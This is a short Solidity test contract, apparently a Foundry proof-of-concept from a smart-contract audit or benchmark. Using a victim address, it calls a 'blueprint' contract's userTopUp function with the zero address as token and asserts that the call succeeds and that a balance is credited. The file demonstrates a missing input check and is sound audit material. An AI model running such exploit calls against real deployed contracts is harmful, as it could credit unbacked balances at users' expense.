// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_511_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address alice = address(0xA11CE);
        _victim(alice);

        vm.prank(alice);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(0), 100e18)
        );

        assertTrue(ok, "zero-address top-up reverted");
        assertGt(blueprint.userTopUpMp(alice, address(0)), 0, "zero-address top-up not credited");
    }
}
